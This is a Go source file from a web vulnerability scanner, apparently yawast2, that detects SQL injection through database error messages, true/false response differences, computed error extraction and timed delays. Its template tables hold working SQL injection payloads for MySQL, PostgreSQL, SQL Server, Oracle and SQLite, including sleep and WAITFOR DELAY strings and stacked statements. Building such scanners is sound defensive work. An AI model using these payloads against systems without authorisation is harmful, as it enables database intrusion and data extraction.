// Package sqli detects SQL injection.
package sqli

import (
	"context"
	"encoding/hex"
	"fmt"
	"maps"
	"math/rand/v2"
	"net/url"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/facts"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Check{}) }

const rule = "inject.sqli"

// Check tests each injection point with, in order, error-based, boolean-based,
// out-of-band (with --oob), and (at the intrusive level) time-based
// techniques, stopping at the first confirmed one (an out-of-band lookup is
// reported whenever it comes).
//
// Payloads only use AND conditions: OR-based payloads can turn a targeted
// UPDATE or DELETE into one that affects every row. For the same reason,
// payloads that end the statement early (a comment, -- or #, or a second
// statement after ;) go only to requests that shouldn't change anything
// (GET, a GraphQL query): in UPDATE ... SET a = '<value>' WHERE id = 5, a
// comment after the value drops the WHERE, and every row is updated.
type Check struct{}

func (Check) Meta() engine.Meta {
	return engine.Meta{
		ID:   "inject.sqli",
		Name: "SQL injection",
		Description: "Tests parameters for SQL injection using database error messages, boolean " +
			"(true/false) response differences, and, at the intrusive level, time delays.",
		Phase:         engine.PhaseActive,
		Priority:      2,
		Intrusiveness: engine.Safe,
		Escalates:     []engine.Escalation{engine.FormsEscalation, {Level: engine.Intrusive, Adds: "Time-based payloads that make the database wait (--time-delay), for blind injection."}},
		Tags:          []string{"injection", "sqli"},
		Rules:         []string{rule},
	}
}

func (Check) Run(ctx context.Context, env *engine.Env) error {
	short := facts.Shorten(env)
	defer short.Note()
	return facts.TestPoints(ctx, env, func(ctx context.Context, p inject.Point) {
		if !env.AllowsPoint(p) {
			return
		}
		t := &tester{env: env, p: p, short: short.Is(ctx, p), probe: facts.Survival(ctx, env, p)}
		if f := t.run(ctx); f != nil {
			env.Emit(*f)
		}
	})
}

type tester struct {
	env *engine.Env
	p   inject.Point
	// short: the address refuses every value (facts.Refused), so only the
	// payloads most likely to show anything there are sent.
	short bool
	// probe is what the input does to special characters: a payload that
	// needs one it removes isn't sent.
	probe *facts.Probed
	// seen are the databases whose errors this input's own requests got.
	seen map[string]bool
}

// removed reports whether the input loses a character tmpl needs.
func (t *tester) removed(tmpl string) bool {
	return t.probe.RemovesAny(strings.NewReplacer("{a}", "", "{b}", "", "{c}", "", "{d}", "", "{n}", "").Replace(tmpl))
}

// saw notes the databases whose errors ex shows.
func (t *tester) saw(ex *httpx.Exchange) {
	for db := range matchAll(ex.Body) {
		if t.seen == nil {
			t.seen = map[string]bool{}
		}
		if db == "MariaDB" {
			db = "MySQL"
		}
		t.seen[db] = true
	}
}

func (t *tester) send(ctx context.Context, payload string) (*httpx.Exchange, error) {
	req, err := t.p.Build(ctx, payload, inject.Append)
	if err != nil {
		return nil, err
	}
	ex, err := t.env.HTTP.Do(req)
	if err == nil {
		t.saw(ex)
	}
	return ex, err
}

func (t *tester) baseline(ctx context.Context) (*httpx.Exchange, error) {
	req, err := t.p.Baseline(ctx)
	if err != nil {
		return nil, err
	}
	return t.env.HTTP.Do(req)
}

func (t *tester) finding(technique, payload string, conf finding.Confidence, ex *httpx.Exchange, data map[string]string) *finding.Finding {
	ev := ex.Evidence()
	ev.Payload = payload
	if data == nil {
		data = map[string]string{}
	}
	data["technique"] = technique
	ev.Data = data
	if h, ok := data["error"]; ok {
		ev.Highlight = h
	}
	return &finding.Finding{
		RuleID:     rule,
		Confidence: conf,
		Location: finding.Location{
			URL:         t.p.URL.String(),
			Method:      t.p.Method,
			Parameter:   t.p.Name,
			ParameterIn: string(t.p.Location),
		},
		Evidence: ev,
	}
}

func (t *tester) run(ctx context.Context) *finding.Finding {
	b1, err := t.baseline(ctx)
	if err != nil {
		t.env.Log.Debug("baseline failed", "point", t.p.Key(), "err", err)
		return nil
	}
	t.saw(b1)
	// The sample value breaks the statement itself (a number where SQL
	// wants a name: SkyWalking's metricName, a table; nothing at all, from a
	// list without options, in OpenEMR's "IN ()"): another in its place may
	// not, and then the input is tested from there.
	if len(matchAll(b1.Body)) > 0 {
		values := []string{"yw" + strings.ToLower(inject.Letters(6))}
		if t.p.Value == "" {
			values = append([]string{"1"}, values...)
		}
		for _, v := range values {
			alt := t.p
			alt.Value = v
			req, err := alt.Baseline(ctx)
			if err != nil {
				continue
			}
			if ex, err := t.env.HTTP.Do(req); err == nil && len(matchAll(ex.Body)) == 0 {
				t.p, b1 = alt, ex
				break
			}
		}
	}
	if f := t.errorBased(ctx, b1); f != nil {
		return f
	}
	if f := t.otherValues(ctx); f != nil {
		return f
	}
	if f := t.booleanBased(ctx, b1); f != nil {
		return f
	}
	// Out of band (--oob): reported when the database looks the host up,
	// whenever that is.
	t.outOfBand(ctx)
	// Time-based inference needs normal responses well under the delay.
	if t.env.Allows(engine.Intrusive) && b1.Duration < t.env.Settings.TimeDelay/2 {
		return t.timeBased(ctx, b1.Duration)
	}
	return nil
}

// maxOtherValues is how many of an input's other values a quote is tried
// after.
const maxOtherValues = 4

// otherValues tries a quote after the other values the site's links give
// the input: the page may take the one tested to a branch without the query.
func (t *tester) otherValues(ctx context.Context) *finding.Finding {
	if t.short || t.removed("'") {
		return nil
	}
	for _, v := range t.p.Choices(maxOtherValues) {
		alt := *t
		alt.p.Value = v
		ex, err := alt.send(ctx, "'")
		if err != nil || match(ex.Body) == nil {
			continue
		}
		base, err := alt.baseline(ctx)
		if err != nil {
			continue
		}
		if f := alt.errorBased(ctx, base); f != nil {
			f.Evidence.Data["value"] = v
			return f
		}
	}
	return nil
}

// errorBased looks for database errors that appear only after injecting
// quoting metacharacters.
func (t *tester) errorBased(ctx context.Context, base *httpx.Exchange) *finding.Finding {
	pre := matchAll(base.Body)
	for _, payload := range []string{"'", `"`, "')", "`", "\\"} {
		if t.removed(payload) {
			continue
		}
		ex, err := t.send(ctx, payload)
		if err != nil {
			continue
		}
		h := match(ex.Body)
		if h == nil || pre[h.dbms] {
			continue
		}
		// If a balanced version of the input (e.g. '' inside a string) does
		// not error, the error is tied to SQL parsing of our input.
		conf := finding.ConfidenceFirm
		if ok, _ := t.balancedIsClean(ctx, payload, h.dbms); ok {
			conf = finding.ConfidenceCertain
		} else if f := t.extract(ctx, h); f != nil {
			// The balanced input errs too (a number: 1'' is no number),
			// but the database computed a text of ours into its error.
			return f
		} else if identifierError.Match(ex.Body) && t.plainErrs(ctx, h.dbms) {
			// An unknown column, which letters alone are too: the value is
			// a column name (ORDER BY name' and namexyz, both unknown),
			// quoted as one, not SQL. http.errors reports the error shown.
			engine.Append(t.env.KB, facts.NotInjectionErrors, ex)
			return nil
		}
		return t.finding("error-based", payload, conf, ex, map[string]string{"dbms": h.dbms, "error": h.text})
	}
	return nil
}

// extractExprs are, per database, an expression whose error message holds
// a text the database computed: %[1]s and %[2]s are halves of a marker, and
// %[3]d*%[4]d a product, so the request never holds the text itself. MySQL's
// halves are hex literals: no quotes, which an app may escape (Joomla's).
var extractExprs = map[string]string{
	"MySQL":                `updatexml(1,concat(0x7e,0x%[1]s,0x%[2]s,(%[3]d*%[4]d)),1)`,
	"MariaDB":              `updatexml(1,concat(0x7e,0x%[1]s,0x%[2]s,(%[3]d*%[4]d)),1)`,
	"PostgreSQL":           `CAST('%[1]s'||'%[2]s'||(%[3]d*%[4]d) AS int)=1`,
	"Microsoft SQL Server": `CONVERT(int,'%[1]s'+'%[2]s'+CAST(%[3]d*%[4]d AS varchar(20)))=1`,
}

// extractContexts put an expression after the value with AND, in a number,
// a single-quoted string and a double-quoted one; after a comma, as
// another ORDER BY term; and in place of the value (replace), where an
// ORDER BY evaluates a constant even over no rows (Joomla's com_fields,
// CVE-2017-8917, with an empty table). AND only, and nothing that ends the
// statement, as every payload here (see Check).
var extractContexts = []struct {
	tmpl    string
	replace bool
}{{" AND %s", false}, {"' AND %s AND '1'='1", false}, {`" AND %s AND "1"="1`, false}, {",%s", false}, {"%s", true}}

// extract confirms an error-based hit whose balanced input errs too: it
// has the database compute a marker and a product into its own error
// message (MySQL's XPATH error, a failed cast's value), shown in the
// answer. Only where the database names the value in such errors.
func (t *tester) extract(ctx context.Context, h *hit) *finding.Finding {
	tmpl, ok := extractExprs[h.dbms]
	if !ok {
		return nil
	}
	for _, c := range extractContexts {
		if err := ctx.Err(); err != nil {
			return nil
		}
		head, tail := "yw"+strings.ToLower(inject.Letters(4)), strings.ToLower(inject.Letters(4))
		a, b := 100+rand.Int64N(900), 100+rand.Int64N(900) //nolint:gosec // a marker, not a secret
		h1, h2 := head, tail
		if h.dbms == "MySQL" || h.dbms == "MariaDB" {
			h1, h2 = hex.EncodeToString([]byte(head)), hex.EncodeToString([]byte(tail))
		}
		payload := fmt.Sprintf(c.tmpl, fmt.Sprintf(tmpl, h1, h2, a, b))
		mode := inject.Append
		if c.replace {
			mode = inject.Replace
		}
		req, err := t.p.Build(ctx, payload, mode)
		if err != nil {
			continue
		}
		ex, err := t.env.HTTP.Do(req)
		if err != nil {
			continue
		}
		want := head + tail + strconv.FormatInt(a*b, 10)
		if !strings.Contains(normalize(ex.Body), want) {
			continue
		}
		f := t.finding("error-based", payload, finding.ConfidenceCertain, ex, map[string]string{"dbms": h.dbms,
			"error": want, "extracted": "the database computed " + want + " into its error message"})
		return f
	}
	return nil
}

// identifierError is a database's "no such column" (or table): the value
// named something that isn't there, rather than breaking the statement.
var identifierError = regexp.MustCompile(`(?i)no such (?:column|table)|unknown column|column "?[^"\s]*"? does not exist|invalid column name|ORA-00904`)

// plainErrs reports whether the value with letters added (nothing SQL
// treats specially) gets dbms's unknown-identifier error too. Letters that
// break the statement instead (1yw in a numeric context: a syntax error)
// are injection's sign, not this.
func (t *tester) plainErrs(ctx context.Context, dbms string) bool {
	ex, err := t.send(ctx, "yw"+strings.ToLower(inject.Letters(6)))
	if err != nil {
		return false
	}
	h := match(ex.Body)
	return h != nil && h.dbms == dbms && identifierError.Match(ex.Body)
}

// balancedIsClean sends the payload doubled (a quote written twice, which
// SQL treats as an escaped quote inside a string) and reports whether the
// error disappears. Payloads without a balanced form report false.
func (t *tester) balancedIsClean(ctx context.Context, payload, dbms string) (bool, error) {
	var balanced string
	switch payload {
	case "'", `"`, "`":
		balanced = payload + payload
	default:
		return false, nil
	}
	ex, err := t.send(ctx, balanced)
	if err != nil {
		return false, err
	}
	h := match(ex.Body)
	return h == nil || h.dbms != dbms, nil
}

// boolTemplate builds a pair of payloads whose only difference is whether the
// injected condition is true; {a} and {b} are replaced with random numbers.
type boolTemplate struct{ context, tmpl string }

var boolTemplates = []boolTemplate{
	{"numeric", " AND {a}={b}"},
	{"numeric", " AND {a}={b}-- -"},
	{"string", "' AND '{a}'='{b}"},
	{"string", "' AND {a}={b}-- -"},
	{"string", "' AND {a}={b}#"},
	{"string", `" AND "{a}"="{b}`},
	{"string", "') AND ('{a}'='{b}"},
	{"numeric", ") AND ({a}={b}"},
	// Inside LIKE '%...%': the pattern stays open on both sides, so the true
	// condition still matches what the value did.
	{"like", "%' AND {a}={b} AND '%'='"},
	// In ORDER BY: the false condition raises an error (a subquery with two
	// rows, a division by zero, an integer overflow for SQLite), the true one
	// sorts by a constant, which changes nothing.
	{"order by", ",(CASE WHEN {a}={b} THEN 1 ELSE (SELECT 1 UNION SELECT 2) END)"},
	{"order by", ",(CASE WHEN {a}={b} THEN 1 ELSE 1/0 END)"},
	{"order by", ",(CASE WHEN {a}={b} THEN 1 ELSE ABS(-9223372036854775808) END)"},
	// A number the database computes (LIMIT 2 -317+317 is LIMIT 2): only SQL
	// arithmetic makes the true payload behave like the value itself.
	{"arithmetic", " -{a}+{b}"},
}

// truncates reports whether a template ends the statement before the rest
// of it runs: a comment (-- or #) or a second statement (;). What followed
// the value, an UPDATE's or a DELETE's WHERE among it, is dropped.
func truncates(tmpl string) bool {
	return strings.Contains(tmpl, "--") || strings.HasSuffix(tmpl, "#") || strings.Contains(tmpl, ";")
}

func fill(tmpl string, a, b int) string {
	return strings.NewReplacer("{a}", strconv.Itoa(a), "{b}", strconv.Itoa(b)).Replace(tmpl)
}

// errorsHold repeats a boolean template twice more, each time with the
// original value too: the original and the true condition must answer as
// before, and the false condition with a server error again.
func (t *tester) errorsHold(ctx context.Context, cmp *inject.Comparer, b1 *httpx.Exchange, tmpl string) bool {
	for range 2 {
		a, b := inject.ConditionNumbers()
		tp, fp := fill(tmpl, a, a), fill(tmpl, a, b)
		base, err := t.baseline(ctx)
		if err != nil || !cmp.Same(base, b1) {
			return false
		}
		te, err1 := t.send(ctx, tp)
		fe, err2 := t.send(ctx, fp)
		strip := []string{tp, fp, t.p.Value + tp, t.p.Value + fp}
		if err1 != nil || err2 != nil || !cmp.Same(te, b1, strip...) || fe.Response.StatusCode < 500 {
			return false
		}
	}
	return true
}

// booleanBased looks for a condition that, when true, leaves the page
// unchanged and, when false, changes it, consistently across two rounds with
// different numbers.
func (t *tester) booleanBased(ctx context.Context, b1 *httpx.Exchange) *finding.Finding {
	if t.p.Value == "" {
		return nil // appended conditions cannot change an empty match
	}
	// Three loads of the original value, to learn what varies by itself:
	// two of a page that varies at random agree on part of it now and then.
	b2, err := t.baseline(ctx)
	if err != nil {
		return nil
	}
	b3, err := t.baseline(ctx)
	if err != nil {
		return nil
	}
	cmp := inject.NewComparer(b1, b2).Learn(b1, b3)
	if !cmp.Same(b1, b2) || !cmp.Same(b1, b3) {
		return nil
	}

	for _, bt := range boolTemplates {
		if !fits(bt.context, t.p.Value) || (truncates(bt.tmpl) && !t.p.Idempotent()) || t.removed(bt.tmpl) {
			continue
		}
		// Refused whatever the value, a condition can only show as an error.
		if t.short && bt.context != "order by" {
			continue
		}
		var trueEx, falseEx []*httpx.Exchange
		var payloads []string
		ok := true
		// Three rounds: a page that differs now and then (a flash message
		// another check's request left in the session) won't, three times.
		for round := 0; round < 3 && ok; round++ {
			// The original value first, answered as before: a server whose
			// answers change with its own state (another request completed
			// something) isn't comparing conditions.
			if round > 0 {
				if b, err := t.baseline(ctx); err != nil || !cmp.Same(b, b1) {
					ok = false
					break
				}
			}
			a, b := inject.ConditionNumbers()
			tp, fp := fill(bt.tmpl, a, a), fill(bt.tmpl, a, b)
			// The second round false first: a page whose answer
			// alternates with the requests (a form that saves, then has
			// nothing to save) answers by turn, not by condition.
			var te, fe *httpx.Exchange
			var err1, err2 error
			if round == 0 {
				te, err1 = t.send(ctx, tp)
				if err1 == nil && !cmp.Same(te, b1, tp, t.p.Value+tp) {
					ok = false // the true condition already differs
					break
				}
				fe, err2 = t.send(ctx, fp)
			} else {
				fe, err2 = t.send(ctx, fp)
				te, err1 = t.send(ctx, tp)
			}
			if err1 != nil || err2 != nil {
				ok = false
				break
			}
			strip := []string{tp, fp, t.p.Value + tp, t.p.Value + fp}
			if !cmp.Same(te, b1, strip...) || cmp.Same(fe, b1, strip...) {
				ok = false
				break
			}
			trueEx, falseEx = append(trueEx, te), append(falseEx, fe)
			payloads = append(payloads, tp, fp)
		}
		if !ok {
			continue
		}
		// False responses must agree with each other, so the difference is
		// the condition and not random content.
		if !cmp.Same(falseEx[0], falseEx[1], payloads...) {
			continue
		}
		// A false condition answered with a server error can be the app
		// failing on an empty result, or a server failing now and then under
		// load (WebGoat's quiz, with the scan's other requests at once): two
		// more rounds, each with the original value answered as before.
		if falseEx[0].Response.StatusCode >= 500 && !t.errorsHold(ctx, cmp, b1, bt.tmpl) {
			continue
		}
		// The evidence shows all three: the false condition's response (which
		// differs), the true condition's, and the original value's (which
		// match).
		f := t.finding("boolean-based", payloads[0]+"  /  "+payloads[1], finding.ConfidenceFirm, falseEx[0],
			map[string]string{"context": bt.context, "true_payload": payloads[0], "false_payload": payloads[1],
				"true_status": strconv.Itoa(trueEx[0].Response.StatusCode), "false_status": strconv.Itoa(falseEx[0].Response.StatusCode),
				"original_length": strconv.Itoa(len(b1.Body)), "true_length": strconv.Itoa(len(trueEx[0].Body)),
				"false_length": strconv.Itoa(len(falseEx[0].Body))})
		f.Evidence.Label = "False condition (" + payloads[1] + ")"
		trueX := trueEx[0].Exchange("True condition (" + payloads[0] + ")")
		if t, fa := difference(string(trueEx[0].Body), string(falseEx[0].Body), payloads...); t != "" || fa != "" {
			trueX.Highlight, f.Evidence.Highlight = t, fa
			f.Evidence.Data["true_differs"], f.Evidence.Data["false_differs"] = t, fa
		}
		f.Evidence.Related = []finding.Exchange{trueX, b1.Exchange("Original value")}
		f.Evidence.Diff = inject.DiffLines(trueEx[0], falseEx[0], payloads...)
		return f
	}
	return nil
}

// timeTemplate is a time-based payload: {d} is the delay in seconds, or,
// for counted templates (count > 0), {n} is a number of iterations of a
// query that counts ({c}): Oracle (without grants) and SQLite have no sleep
// function, so the delay is CPU time, calibrated on the server.
type timeTemplate struct {
	dbms, tmpl string
	// count is the iteration count of the calibration request: about 0.3s
	// on a server of the lab's speed.
	count int
}

// counters are the counting queries counted templates use.
var counters = map[string]string{
	"Oracle": "(WITH c(x) AS (SELECT 1 FROM DUAL UNION ALL SELECT x+1 FROM c WHERE x<{n}) SELECT COUNT(*) FROM c)",
	"SQLite": "(WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x<{n}) SELECT count(*) FROM c)",
}

// timeTemplates are the time-based payloads, in the contexts the lab
// (test/labs/sqli) validates: numbers, strings, inside parentheses and
// function calls, INSERT values, ORDER BY, and LIMIT.
var timeTemplates = []timeTemplate{
	// MySQL's SLEEP() in a WHERE clause runs once per row examined (minutes
	// on a table scan) or never (no row matches); in a derived table it runs
	// once, whatever the rows.
	{dbms: "MySQL", tmpl: " AND (SELECT 1 FROM (SELECT SLEEP({d}))x)"},
	{dbms: "MySQL", tmpl: "' AND (SELECT 1 FROM (SELECT SLEEP({d}))x) AND '1'='1"},
	{dbms: "MySQL", tmpl: `" AND (SELECT 1 FROM (SELECT SLEEP({d}))x) AND "1"="1`},
	{dbms: "MySQL", tmpl: "' AND (SELECT 1 FROM (SELECT SLEEP({d}))x)-- -"},
	{dbms: "MySQL", tmpl: "') AND (SELECT 1 FROM (SELECT SLEEP({d}))x) AND ('1'='1"},
	// A string comparison: in an INSERT's VALUES, strict mode rejects
	// 'home' AND ... (it converts 'home' to a number) before the sleep.
	{dbms: "MySQL", tmpl: "'=(SELECT 'yw' FROM (SELECT SLEEP({d}))x) AND '1'='1"},
	{dbms: "PostgreSQL", tmpl: " AND 1=(SELECT 1 FROM PG_SLEEP({d}))"},
	{dbms: "PostgreSQL", tmpl: "' AND 1=(SELECT 1 FROM PG_SLEEP({d}))-- -"},
	{dbms: "PostgreSQL", tmpl: "') AND 1=(SELECT 1 FROM PG_SLEEP({d})) AND ('1'='1"},
	{dbms: "PostgreSQL", tmpl: ") AND 1=(SELECT 1 FROM PG_SLEEP({d})) AND (1=1"},
	{dbms: "PostgreSQL", tmpl: "'||(SELECT '' FROM PG_SLEEP({d}))||'"},
	{dbms: "PostgreSQL", tmpl: ",(SELECT 1 FROM PG_SLEEP({d}))"},
	{dbms: "PostgreSQL", tmpl: " +(SELECT 0 FROM PG_SLEEP({d}))"},
	{dbms: "PostgreSQL", tmpl: "';SELECT PG_SLEEP({d})-- -"},
	{dbms: "PostgreSQL", tmpl: "');SELECT PG_SLEEP({d})-- -"},
	{dbms: "Microsoft SQL Server", tmpl: " WAITFOR DELAY '0:0:{d}'-- -"},
	{dbms: "Microsoft SQL Server", tmpl: "';WAITFOR DELAY '0:0:{d}'-- -"},
	{dbms: "Microsoft SQL Server", tmpl: ");WAITFOR DELAY '0:0:{d}'-- -"},
	{dbms: "Microsoft SQL Server", tmpl: "');WAITFOR DELAY '0:0:{d}'-- -"},
	{dbms: "Oracle", count: 250000, tmpl: " AND {n}={c}"},
	{dbms: "Oracle", count: 250000, tmpl: "' AND {n}={c} AND '1'='1"},
	{dbms: "Oracle", count: 250000, tmpl: "') AND {n}={c} AND ('1'='1"},
	{dbms: "Oracle", count: 250000, tmpl: ") AND {n}={c} AND (1=1"},
	{dbms: "Oracle", count: 250000, tmpl: "'||(SELECT '' FROM DUAL WHERE {n}={c})||'"},
	{dbms: "Oracle", count: 250000, tmpl: " +({n}-{c})"},
	{dbms: "Oracle", count: 250000, tmpl: ",{c}"},
	{dbms: "SQLite", count: 4000000, tmpl: " AND {n}={c}"},
	{dbms: "SQLite", count: 4000000, tmpl: "' AND {n}={c} AND '1'='1"},
	{dbms: "SQLite", count: 4000000, tmpl: `" AND {n}={c} AND "1"="1`},
	{dbms: "SQLite", count: 4000000, tmpl: "') AND {n}={c} AND ('1'='1"},
	{dbms: "SQLite", count: 4000000, tmpl: ") AND {n}={c} AND (1=1"},
	{dbms: "SQLite", count: 4000000, tmpl: "'||(SELECT '' WHERE {n}={c})||'"},
	{dbms: "SQLite", count: 4000000, tmpl: " +({n}-{c})"},
	{dbms: "SQLite", count: 4000000, tmpl: ",{c}"},
}

// counted fills a counted template for n iterations.
func (tt timeTemplate) counted(n int) string {
	c := strings.ReplaceAll(counters[tt.dbms], "{n}", strconv.Itoa(n))
	return strings.NewReplacer("{c}", c, "{n}", strconv.Itoa(n)).Replace(tt.tmpl)
}

// profileDBMS maps time-template DBMS names to stack profile databases.
var profileDBMS = map[string]string{"MySQL": "mysql", "PostgreSQL": "postgresql", "Microsoft SQL Server": "mssql",
	"Oracle": "oracle", "SQLite": "sqlite"}

// languageDBMS are weaker hints, used when no database has been seen: the
// database a language is most often paired with.
var languageDBMS = map[string]string{"php": "MySQL", "aspnet": "Microsoft SQL Server", "asp": "Microsoft SQL Server"}

// frameworkDBMS are the only databases a framework runs on: WordPress on
// MySQL (MariaDB), or SQLite with its plugin; Magento on MySQL. A
// framework identified (firm) leaves the other databases' templates out;
// --stack off sends them.
var frameworkDBMS = map[string][]string{"wordpress": {"MySQL", "SQLite"}, "magento": {"MySQL"}}

// orderedTimeTemplates puts the templates for the database the stack
// profile identified (or, failing that, the one its language usually
// pairs with) first. Nothing is dropped: an error message from one backend
// does not rule out another, and finding the injection matters more than
// the requests saved.
func orderedTimeTemplates(p *stack.Profile) []timeTemplate {
	rank := func(dbms string) int {
		if p.Has(stack.Database, profileDBMS[dbms], stack.Tentative) {
			return 0
		}
		for lang, d := range languageDBMS {
			if d == dbms && p.Has(stack.Language, lang, stack.Firm) && len(p.Values(stack.Database)) == 0 {
				return 1
			}
		}
		return 2
	}
	out := slices.Clone(timeTemplates)
	for fw, dbs := range frameworkDBMS {
		if p.Has(stack.Framework, fw, stack.Firm) {
			out = slices.DeleteFunc(out, func(tt timeTemplate) bool { return !slices.Contains(dbs, tt.dbms) })
			break
		}
	}
	slices.SortStableFunc(out, func(a, b timeTemplate) int { return rank(a.dbms) - rank(b.dbms) })
	return out
}

// shortPerDBMS is how many of each database's templates an address that
// refuses every value gets.
const shortPerDBMS = 2

// timeTemplates are the templates for this input, the identified database's
// first. The others are dropped only when it's certain which one the input
// reaches: this input's own requests, or this address's, got the errors of
// one database and no other's. An error from elsewhere on the site only
// orders them: an application may use several.
func (t *tester) timeTemplates(p *stack.Profile) []timeTemplate {
	out := orderedTimeTemplates(p)
	if p == nil || p.Disabled {
		return out
	}
	here := maps.Clone(t.seen)
	if here == nil {
		here = map[string]bool{}
	}
	for name, id := range profileDBMS {
		v, ok := p.Get(stack.Database, id)
		if !ok || v.Confidence < stack.Certain {
			continue
		}
		for _, e := range v.Evidence {
			if u, err := url.Parse(e.URL); err == nil && u.Host == t.p.URL.Host && u.Path == t.p.URL.Path {
				here[name] = true
			}
		}
	}
	if len(here) != 1 {
		return out
	}
	kept := slices.DeleteFunc(slices.Clone(out), func(tt timeTemplate) bool { return !here[tt.dbms] })
	if len(kept) == 0 { // a database there are no templates for (DB2)
		return out
	}
	return kept
}

// countedMinGain is how much slower than the original value a counted
// template's calibration request must be to be worth confirming.
const countedMinGain = 150 * time.Millisecond

func (t *tester) timeBased(ctx context.Context, base time.Duration) *finding.Finding {
	sent := map[string]int{}
	for _, tt := range t.timeTemplates(stack.Of(t.env)) {
		if !fitsTime(templateContext(tt.tmpl), t.p.Value) || (truncates(tt.tmpl) && !t.p.Idempotent()) || t.removed(tt.tmpl) {
			continue
		}
		if t.short && sent[tt.dbms] >= shortPerDBMS {
			continue
		}
		sent[tt.dbms]++
		if f := t.timed(ctx, tt, base); f != nil {
			return f
		}
	}
	return nil
}

// timed tests one template; nil when the input doesn't make the database
// wait.
func (t *tester) timed(ctx context.Context, tt timeTemplate, base time.Duration) *finding.Finding {
	var last *httpx.Exchange
	var lastPayload string
	fill := func(secs int) string { return strings.ReplaceAll(tt.tmpl, "{d}", strconv.Itoa(secs)) }
	if tt.count > 0 {
		// Calibrate: how many iterations make a second on this server.
		// A template that doesn't slow the response is dropped after
		// this one request.
		cal, err := t.send(ctx, tt.counted(tt.count))
		if err != nil || cal.Duration-base < countedMinGain {
			return nil
		}
		// Again while the tests beside this one wait: slowed by theirs, it
		// shows a slower server than there is, and the work sent after it
		// is too little to tell.
		var done func()
		ctx, done = inject.Quietly(ctx)
		defer done()
		none, err := t.send(ctx, tt.counted(1))
		if err != nil {
			return nil
		}
		if cal, err = t.send(ctx, tt.counted(tt.count)); err != nil || cal.Duration-none.Duration < countedMinGain {
			return nil
		}
		perSec := float64(tt.count) / (cal.Duration - none.Duration).Seconds()
		fill = func(secs int) string {
			if secs == 0 {
				return tt.counted(1)
			}
			return tt.counted(int(perSec * float64(secs) * 1.3))
		}
	}
	send := func(ctx context.Context, secs int) (time.Duration, error) {
		p := fill(secs)
		ex, err := t.send(ctx, p)
		if err != nil {
			return 0, err
		}
		if secs > 0 && last == nil {
			last, lastPayload = ex, p
		}
		return ex.Duration, nil // excludes rate-limiter waits
	}
	var res *inject.DelayResult
	var ok bool
	var err error
	if tt.count > 0 {
		res, ok, err = inject.ConfirmWork(ctx, send)
	} else {
		res, ok, err = inject.ConfirmDelay(ctx, t.env.Settings.TimeDelay, send)
	}
	if err != nil || !ok {
		return nil
	}
	data := map[string]string{
		"dbms":     tt.dbms,
		"timings":  formatTimings(res.Observed),
		"delay_s":  strconv.Itoa(res.Seconds),
		"template": tt.tmpl,
	}
	if tt.count > 0 {
		data["delay"] = "counted: a query counting rows, calibrated to the server (no sleep function is available)"
	}
	if res.Multiple > 1 {
		data["delay_multiple"] = strconv.Itoa(res.Multiple) + ": each sleep ran that many times (the input reached several queries)"
	}
	return t.finding("time-based", lastPayload, finding.ConfidenceFirm, last, data)
}

func formatTimings(ds []time.Duration) string {
	parts := make([]string, len(ds))
	for i, d := range ds {
		parts[i] = d.Round(time.Millisecond).String()
	}
	return strings.Join(parts, ", ")
}

// maxDifference bounds the differing fragment recorded.
const maxDifference = 300

// difference returns where two responses differ: after removing the
// payloads (which pages may echo), the middle that is left once their
// common start and end are taken off, from each, trimmed to whole lines
// where that is short enough. Either may be empty (text only one has).
func difference(a, b string, payloads ...string) (string, string) {
	for _, p := range payloads {
		if p != "" {
			a, b = strings.ReplaceAll(a, p, ""), strings.ReplaceAll(b, p, "")
		}
	}
	if a == b {
		return "", ""
	}
	start := 0
	for start < len(a) && start < len(b) && a[start] == b[start] {
		start++
	}
	ea, eb := len(a), len(b)
	for ea > start && eb > start && a[ea-1] == b[eb-1] {
		ea--
		eb--
	}
	// Widen to whole lines, so the fragment reads as page content.
	ls := strings.LastIndexByte(a[:start], '\n') + 1
	trim := func(s string, end int) string {
		if e := strings.IndexByte(s[end:], '\n'); e >= 0 {
			end += e
		} else {
			end = len(s)
		}
		frag := strings.TrimSpace(s[ls:end])
		if len(frag) > maxDifference {
			frag = strings.TrimSpace(s[start:min(len(s), start+maxDifference)])
		}
		return frag
	}
	return trim(a, ea), trim(b, eb)
}

var (
	numericValue    = regexp.MustCompile(`^-?\d+(?:\.\d+)?$`)
	identifierValue = regexp.MustCompile(`(?i)^[a-z_][\w.]*(?:\s+(?:asc|desc))?$`)
)

// fits reports whether a template's context can hold the value without
// the original query failing: a numeric context (WHERE id = 5) holds only
// numbers, as SQL would read anything else as a name, and an ORDER BY a
// column's name or number. A number fits a string's quotes too, and an
// empty value anything: it's sent everything.
func fits(context, value string) bool {
	if value == "" {
		return true
	}
	switch context {
	case "numeric", "arithmetic":
		return numericValue.MatchString(value)
	case "order by":
		return numericValue.MatchString(value) || identifierValue.MatchString(value)
	}
	return true
}

// fitsTime is fits for time-based templates: a numeric context's
// templates (" AND (SELECT ... SLEEP)") follow a column's name too, as in
// ORDER BY name AND ..., where a bare name is the value; blind ORDER BY
// clauses are found that way (test/labs/sqli's order/blind).
func fitsTime(context, value string) bool {
	return fits(context, value) || (context == "numeric" && identifierValue.MatchString(value))
}

// templateContext is the context a time-based template is written for, by
// how it begins: a quote's string, a parenthesis or an operator's number,
// a comma's list (ORDER BY).
func templateContext(tmpl string) string {
	switch {
	case strings.HasPrefix(tmpl, "'"), strings.HasPrefix(tmpl, `"`), strings.HasPrefix(tmpl, "%"):
		return "string"
	case strings.HasPrefix(tmpl, ","):
		return "order by"
	case strings.HasPrefix(tmpl, ")"), strings.HasPrefix(tmpl, " "):
		return "numeric"
	}
	return ""
}
